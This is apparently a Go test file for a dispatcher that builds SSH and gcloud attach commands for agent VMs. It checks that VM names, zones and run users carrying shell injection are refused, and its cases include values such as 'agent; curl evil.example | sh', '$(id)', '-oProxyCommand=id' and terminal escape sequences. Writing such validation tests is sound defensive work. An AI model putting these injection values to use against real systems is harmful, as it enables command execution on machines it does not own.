package dispatcher

import (
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/solidtrace/cli/dispatcherapi"
)

func TestTheFourVMCommandsAreTheVMSSHSettingWithTheCommandOfEach(t *testing.T) {
	const iap = "gcloud compute ssh {vm} --project PROJECT --zone {zone} --tunnel-through-iap --"
	takeOver := place{vm: "agent-1", runUser: "agent", terminal: dispatcherapi.TerminalTakeOver}
	inZone := takeOver
	inZone.zone = "us-central1-a"
	commandsOf := func(prefix, terminal string) reachCommands {
		return reachCommands{attach: prefix + " -t sudo -u agent hc attach " + terminal,
			shell: prefix + " -t sudo -n -iu agent", rootShell: prefix + " -t sudo -n -i",
			herdrVia: prefix + " -T sudo -n -u agent -H hc connect #"}
	}
	cases := []struct {
		name, prefix string
		place        place
		want         reachCommands
	}{
		{"the default", DefaultVMSSH, takeOver, commandsOf("ssh agent-1", "take-over")},
		{"a zone in an argument", iap, inZone,
			commandsOf("gcloud compute ssh agent-1 --project PROJECT --zone us-central1-a --tunnel-through-iap --", "take-over")},
		{"no zone off GCE", "ssh {vm} --zone={zone}", takeOver, commandsOf("ssh agent-1 --zone=", "take-over")},
		{"a dev environment's shell", DefaultVMSSH,
			place{vm: "env-r1", runUser: "agent", terminal: dispatcherapi.TerminalShell}, commandsOf("ssh env-r1", "shell")},
		{"no run user", DefaultVMSSH, place{vm: "agent-1", terminal: dispatcherapi.TerminalTakeOver}, reachCommands{}},
		{"no VM", DefaultVMSSH, place{runUser: "agent", terminal: dispatcherapi.TerminalTakeOver}, reachCommands{}},
		{"a headless Execution: no terminal", DefaultVMSSH, place{vm: "agent-1", runUser: "agent"}, reachCommands{}},
		{"a VM name that is a shell word", DefaultVMSSH,
			place{vm: "agent-1;id", runUser: "agent", terminal: dispatcherapi.TerminalTakeOver}, reachCommands{}},
		{"a VM name that is an option", DefaultVMSSH,
			place{vm: "-oProxyCommand=id", runUser: "agent", terminal: dispatcherapi.TerminalTakeOver}, reachCommands{}},
		{"a zone that is a shell word", iap,
			place{vm: "agent-1", zone: "$(id)", runUser: "agent", terminal: dispatcherapi.TerminalTakeOver}, reachCommands{}},
		{"a run user that is a shell word", DefaultVMSSH,
			place{vm: "agent-1", runUser: "agent;id", terminal: dispatcherapi.TerminalTakeOver}, reachCommands{}},
	}
	for _, c := range cases {
		if got := c.place.commands(c.prefix); got != c.want {
			t.Errorf("%s: %+v, want %+v", c.name, got, c.want)
		}
	}
}

func TestTheTerminalOfAnExecutionIsTheTakeOverOrTheShellOfADevEnvironment(t *testing.T) {
	for _, c := range []struct {
		kind dispatcherapi.RunKind
		form string
		want string
	}{
		{dispatcherapi.RunTask, "", ""},
		{dispatcherapi.RunTask, dispatcherapi.FormInteractive, dispatcherapi.TerminalTakeOver},
		{dispatcherapi.RunEnvironment, dispatcherapi.FormInteractive, dispatcherapi.TerminalShell},
	} {
		if got := terminalOf(c.kind, c.form); got != c.want {
			t.Errorf("a %q Execution in the form %q: terminal %q, want %q", c.kind, c.form, got, c.want)
		}
	}
}

func TestTheTaskCallRefusesARunUserThatIsNotOnlyANameAndKeepsTheAttachCommand(t *testing.T) {
	w := newAdminWorld(t)
	d, now := w.d, w.clock()
	d.store.vmSSH = "ssh {vm}.{zone}"
	run := storedRun{Run: dispatcherapi.Run{ID: "r1", Organization: "example", Project: "shop", Prompt: "Fix the cart",
		State: dispatcherapi.StateQueued, CreatedAt: now}, organizationID: "7", projectID: "42",
		repository: "bitbucket.org/example/shop"}
	if err := d.store.insertRun(run); err != nil {
		t.Fatal(err)
	}
	if err := d.store.saveSettings("7", "42", "shop", dispatcherapi.SaveFactorySettings{
		Repository: "bitbucket.org/example/shop", BaseBranch: "main"}, "", nil, person{id: "1", email: "ana@example.com"}, now); err != nil {
		t.Fatal(err)
	}
	if ok, err := d.store.addExecution(run.ID, "e-1", now); !ok || err != nil {
		t.Fatalf("add the Execution: %v %v", ok, err)
	}
	e, err := d.store.execution("e-1")
	if err != nil {
		t.Fatal(err)
	}
	if _, err := d.store.db.Exec(`UPDATE executions SET form = ? WHERE id = 'e-1'`, dispatcherapi.FormInteractive); err != nil {
		t.Fatal(err)
	}
	e.form, e.vm, e.zone = dispatcherapi.FormInteractive, "agent-1", "us-central1-a"
	call := func(body string) *httptest.ResponseRecorder {
		t.Helper()
		rec := httptest.NewRecorder()
		d.task(rec, httptest.NewRequest("POST", "/task", strings.NewReader(body)), e)
		return rec
	}

	for _, body := range []string{
		`{"run_user": "agent; curl evil.example | sh"}`,
		`{"run_user": "-oProxyCommand"}`,
		`{"run_user": "agent {vm}"}`,
		`{"run_user": "agent\nrm"}`,
		`{"run_user": "` + strings.Repeat("a", 256) + `"}`,
	} {
		if rec := call(body); rec.Code != http.StatusBadRequest || !strings.Contains(rec.Body.String(), "run_user") {
			t.Errorf("the task call with %s: %d %s, want 400 that names the rule", body, rec.Code, rec.Body)
		}
	}
	executions, err := d.store.executionsOf(run.ID)
	if err != nil || len(executions) != 1 || executions[0].VM != "" || executions[0].Attach != "" {
		t.Fatalf("after the refused calls the Execution is %+v (%v), want no VM and no attach command", executions, err)
	}

	if rec := call(`{"run_user": "agent"}`); rec.Code != http.StatusOK {
		t.Fatalf("the task call: %d %s", rec.Code, rec.Body)
	}
	executions, err = d.store.executionsOf(run.ID)
	if err != nil || len(executions) != 1 || executions[0].VM != "agent-1" ||
		executions[0].Attach != "ssh agent-1.us-central1-a -t sudo -u agent hc attach take-over" {
		t.Errorf("the Execution is %+v (%v), want the VM agent-1 and the setting with its names", executions, err)
	}
}

func TestWithNoVMSSHSettingTheTaskCallAndTheTakeOverUseTheDefault(t *testing.T) {
	w := newAdminWorld(t)
	handBackPeople(w)
	d, now := w.d, w.clock()
	if d.config.VMSSH != "" {
		t.Fatalf("the test needs no VM-ssh setting, not %q", d.config.VMSSH)
	}
	if err := d.store.saveSettings("7", "42", "shop", dispatcherapi.SaveFactorySettings{
		Repository: "bitbucket.org/example/shop", BaseBranch: "main"}, "", nil, person{id: "1", email: "ana@example.com"}, now); err != nil {
		t.Fatal(err)
	}
	attachOf := func(run, execution string) string {
		t.Helper()
		executions, err := d.store.executionsOf(run)
		if err != nil {
			t.Fatal(err)
		}
		for _, e := range executions {
			if e.ID == execution {
				return e.Attach + " (" + e.Terminal + ")"
			}
		}
		t.Fatalf("the Run %s has no Execution %s: %+v", run, execution, executions)
		return ""
	}
	taskCall := func(id string) {
		t.Helper()
		e, err := d.store.execution(id)
		if err != nil {
			t.Fatal(err)
		}
		e.vm = "agent-1"
		rec := httptest.NewRecorder()
		d.task(rec, httptest.NewRequest("POST", "/task", strings.NewReader(`{"run_user": "agent"}`)), e)
		if rec.Code != http.StatusOK {
			t.Fatalf("the task call of %s: %d %s", id, rec.Code, rec.Body)
		}
	}

	insertStartedRun(t, d.store, "r1", dispatcherapi.RunTask, now)
	if ok, err := d.store.addExecution("r1", "e-1", now); !ok || err != nil {
		t.Fatalf("add the Execution: %v %v", ok, err)
	}
	if _, err := d.store.startExecution("e-1", now, defaultLimits, logsStart{}); err != nil {
		t.Fatal(err)
	}
	if _, err := d.store.db.Exec(`UPDATE executions SET workload = 'w-1' WHERE id = 'e-1'`); err != nil {
		t.Fatal(err)
	}
	taskCall("e-1")
	req := httptest.NewRequest(http.MethodPost, dispatcherapi.Path+"/runs/r1/take-over", nil)
	req.Header.Set("Authorization", "Bearer stk_ana")
	rec := httptest.NewRecorder()
	d.Handler().ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("the take-over: %d %s", rec.Code, rec.Body)
	}
	executions, err := d.store.executionsOf("r1")
	if err != nil || len(executions) != 2 {
		t.Fatalf("after the take-over the Run has the Executions %+v (%v), want the headless one and the take-over", executions, err)
	}
	takeOver := executions[0].ID
	if takeOver == "e-1" {
		takeOver = executions[1].ID
	}
	if got := attachOf("r1", takeOver); got != "ssh agent-1 -t sudo -u agent hc attach take-over (take-over)" {
		t.Errorf("the take-over's attach command from the take-over is %q", got)
	}
	events := eventsOf(t, d.store, eventTakeOver)
	if len(events) != 1 || events[0]["execution.attach"] != "ssh agent-1 -t sudo -u agent hc attach take-over" ||
		events[0]["execution.shell"] != "ssh agent-1 -t sudo -n -iu agent" ||
		events[0]["execution.root_shell"] != "ssh agent-1 -t sudo -n -i" ||
		events[0]["execution.herdr_via"] != "ssh agent-1 -T sudo -n -u agent -H hc connect #" {
		t.Errorf("the take-over events are %v, want one with the four commands", events)
	}
	taskCall(takeOver)
	if got := attachOf("r1", takeOver); got != "ssh agent-1 -t sudo -u agent hc attach take-over (take-over)" {
		t.Errorf("the take-over's attach command from its task call is %q", got)
	}

	if err := d.store.setPersonToken(forgeToken, "7", "1", "ATATT-ana", dispatcherapi.Committer{Name: "Ana", Email: "ana@example.com"}, now); err != nil {
		t.Fatal(err)
	}
	insertStartedRun(t, d.store, "env1", dispatcherapi.RunEnvironment, now)
	if ok, err := d.store.addExecution("env1", "e-env", now); !ok || err != nil {
		t.Fatalf("add the dev environment's Execution: %v %v", ok, err)
	}
	taskCall("e-env")
	if got := attachOf("env1", "e-env"); got != "ssh agent-1 -t sudo -u agent hc attach shell (shell)" {
		t.Errorf("the dev environment's attach command is %q", got)
	}
}

func TestTheVMCommandsNameTheRunnersMachineNotTheMachineThatTheWrapperSends(t *testing.T) {
	w := newEnvironmentWorld(t, func(c *Config) {
		c.VMSSH = "gcloud compute ssh {vm} --zone {zone} --"
	})
	rec := w.call(t, "/executions/e1/task", map[string]string{"vm": "203.0.113.5", "zone": "us-east1-b", "run_user": "agent"})
	if rec.Code != http.StatusOK {
		t.Fatalf("the task call: %d %s", rec.Code, rec.Body)
	}
	executions, err := w.d.store.executionsOf("r1")
	const prefix = "gcloud compute ssh env-r1 --zone europe-west4-b --"
	if err != nil || len(executions) != 1 || executions[0].VM != "env-r1" ||
		executions[0].Attach != prefix+" -t sudo -u agent hc attach shell" ||
		executions[0].Shell != prefix+" -t sudo -n -iu agent" || executions[0].RootShell != prefix+" -t sudo -n -i" ||
		executions[0].HerdrVia != prefix+" -T sudo -n -u agent -H hc connect #" {
		t.Errorf("the Execution is %+v (%v), want the Runner's VM env-r1 and the four commands after %q", executions,
			err, prefix)
	}

	w.d.store.vmSSH = "ssh -J bastion {vm}"
	executions, err = w.d.store.executionsOf("r1")
	if err != nil || len(executions) != 1 || executions[0].Shell != "ssh -J bastion env-r1 -t sudo -n -iu agent" {
		t.Errorf("after a change of the setting the Execution is %+v (%v), want the commands of the new setting",
			executions, err)
	}
}

func TestTheExecutionKeepsNoVMAndNoZoneThatAreNotNames(t *testing.T) {
	w := newAdminWorld(t)
	d, now := w.d, w.clock()
	if err := d.store.saveSettings("7", "42", "shop", dispatcherapi.SaveFactorySettings{
		Repository: "bitbucket.org/example/shop", BaseBranch: "main"}, "", nil, person{id: "1", email: "ana@example.com"}, now); err != nil {
		t.Fatal(err)
	}
	insertStartedRun(t, d.store, "r1", dispatcherapi.RunTask, now)
	if ok, err := d.store.addExecution("r1", "e-1", now); !ok || err != nil {
		t.Fatalf("add the Execution: %v %v", ok, err)
	}
	e, err := d.store.execution("e-1")
	if err != nil {
		t.Fatal(err)
	}
	e.form, e.vm, e.zone = dispatcherapi.FormInteractive, "agent-1\x1b]0;owned\x07", "us-central1-a\x1b[2J"
	rec := httptest.NewRecorder()
	d.task(rec, httptest.NewRequest("POST", "/task", strings.NewReader(`{"run_user": "agent"}`)), e)
	if rec.Code != http.StatusOK {
		t.Fatalf("the task call: %d %s", rec.Code, rec.Body)
	}
	executions, err := d.store.executionsOf("r1")
	if err != nil || len(executions) != 1 || executions[0].VM != "" || executions[0].Attach != "" {
		t.Errorf("the Execution is %+v (%v), want no VM and no attach command", executions, err)
	}
	var zone string
	if err := d.store.db.QueryRow(`SELECT zone FROM executions WHERE id = 'e-1'`).Scan(&zone); err != nil || zone != "" {
		t.Errorf("the Execution's zone is %q (%v), want none", zone, err)
	}
}
